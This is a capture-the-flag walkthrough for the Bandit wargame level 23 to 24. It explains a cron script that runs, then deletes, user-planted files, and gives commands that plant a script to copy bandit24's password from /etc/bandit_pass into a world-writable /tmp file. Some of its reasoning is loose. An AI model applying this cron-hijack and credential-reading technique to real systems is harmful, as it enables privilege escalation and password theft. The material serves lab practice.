Problem: A script located n /usr/bin/cronjob_bandit24.sh runs at regular interval.

Script explanation: 
	#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit 
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done


>This script takes the username of the current shell session and saves it in "myname" variable.
>It then navigates to the sub-directory of /foo under /var/spool/"myname" or exit
>It runs a for loop that will check if the owner of a file is bandit23. If it's the case, it executes that file for 60s after which it kills its process and deletes it


Solution:
1. In /var/spool/, there is only bandit24 so if we run the script as it is, it will just exit (|| exit)
	So, we must pass the "myname" variable "bandit24" as value.

	myname="bandit24"
2. Since we only have write permission into /var/spool/bandit24/foo/, we will create the script there and give "bandit24" ability to execute it by giving them permission to do so.
	touch /var/spool/bandit24/foo/file.sh
	chmod 777 /var/spool/bandit24/foo/file.sh
3. Also, since commands in that file will run with bandit24 permissions, we could see the password in /etc/bandit_pass/bandit24
	cat /etc/bandit_pass/bandit24

4. Put the output in our own file that we will give permissions to other(o) to be writtable.
	Let's create it in the /tmp directory:
		mkdir /tmp/my_dir
		touch /tmp/my_dir/file.txt
		chmod o+w /tmp/my_dir/file.txt

5. Remember, we have less than 60 sec to do all of this. So, in order to be quick, i chained the commands into the script in /var/spool/bandit24/foo/file.sh

	echo 'myname="bandit24"; mkdir /tmp/my_dir/; touch /tmp/my_dir/file.txt; chmod o+w /tmp/my_dir/file.txt; cat /etc/bandit_pass/bandit24 > /tmp/my_dir/file.txt' > /var/spool/bandit24/foo/file.sh
6. Immediately after running that, I gave permissions to that file to be executable by other(o) group.
	chmod 777 /var/spool/bandit24/foo/file.sh

7. Wait for a minute or so and you should be able to cat the bandit24's password in :
	/tmp/my_dir/file.txt

	


